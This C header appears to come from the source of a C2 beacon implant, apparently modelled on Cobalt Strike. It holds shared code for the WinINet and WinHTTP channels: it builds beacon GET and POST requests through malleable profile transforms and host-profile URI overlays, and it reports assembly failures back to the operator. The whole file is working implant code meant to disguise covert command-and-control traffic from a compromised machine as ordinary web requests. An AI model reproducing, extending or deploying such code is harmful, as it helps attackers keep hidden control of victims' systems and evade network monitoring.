#pragma once

/* Shared, API-independent pieces of the HTTP C2 channels. Included exactly
 * once per binary by channel.cpp (WinINet) and channel_winhttp.cpp
 * (WinHTTP). The request/response loops themselves stay per-file: every
 * line of them calls a different API with different string widths, and the
 * two files are never compiled into the same binary - a full adapter-layer
 * unification would carry regression risk for zero size benefit. */

#include <windows.h>
#include <stdio.h>
#include <string.h>
#include "beacon.h"
#include "profile.h"
#include "hostprof.h"

/* C2 host the current connection is bound to (set by each http_init) */
static char http_current_host[256];

/* Called by both channels when http_assemble_request refuses a request. The
 * caller has already dropped what was queued; one small error frame goes out in
 * its place so the operator sees it (#286 - the request used to go out cut, and
 * nothing was said). The frame is a few dozen bytes, so it assembles under any
 * profile; the guard keeps a refusal of that frame itself from recursing. */
static int http_assemble_failed_depth = 0;

static void http_assemble_failed(int queued) {
	char text[96];
	if (http_assemble_failed_depth > 0)
		return;
	http_assemble_failed_depth++;
	_snprintf(text, sizeof(text), "request dropped: a profile field did not fit (%d bytes queued)", queued);
	post_error_s(ERROR_HTTP_FIELD_OVERFLOW, text);
	http_assemble_failed_depth--;
}

/* A GET (postbuf == NULL) or a POST request: the malleable client program over the
 * metadata / queued output, the Host Profiles overlay, and the final request URI
 * (path + parameters). myuri is HTTP_URI_MAX bytes and is zeroed here. Returns 1,
 * or 0 when the request must not be sent - the program failed or a field did not
 * fit (profile.h). The URI a matched host profile brings is in place before the
 * program runs, so output appended to the URI lands behind it (#286). */
static int http_assemble_request(profile * myprofile, char * myuri, const char * hook,
                                  int transform_setting, char * data, int dlen,
                                  char * postbuf, int postlen, int is_post) {
	int plen = (postbuf != NULL) ? postlen : dlen;
	const char * hp_uri = hostprof_uri(http_current_host, is_post);

	profile_setup(myprofile, plen);
	/* the uri slot starts as the hook (the profile's URI for this transaction), or
	   as the URI a matched host profile brings in its place */
	if (hp_uri != NULL && hp_uri[0] != '\0') {
		if (profile_field_append(myprofile->uri, HTTP_FIELD_MAX, hp_uri, NULL, NULL, NULL) < 0) {
			profile_free(myprofile, plen);
			return 0;
		}
	}
	else if (hook != NULL) {
		_snprintf(myprofile->uri, HTTP_FIELD_MAX, "%s", hook);
	}
	if (apply(setting_ptr(transform_setting), (int)setting_length(transform_setting), myprofile, data, dlen, postbuf, postlen) != 0 ||
	    !hostprof_apply(http_current_host, myprofile, is_post)) {
		profile_free(myprofile, plen);
		return 0;
	}

	memset(myuri, 0, HTTP_URI_MAX);
	if (strlen(myprofile->parameters) == 0) {
		if (profile_field_append(myuri, HTTP_URI_MAX, myprofile->uri, NULL, NULL, NULL) < 0) {
			profile_free(myprofile, plen);
			return 0;
		}
	}
	else if (profile_field_append(myuri, HTTP_URI_MAX, myprofile->uri, myprofile->parameters, NULL, NULL) < 0) {
		profile_free(myprofile, plen);
		return 0;
	}
	return 1;
}
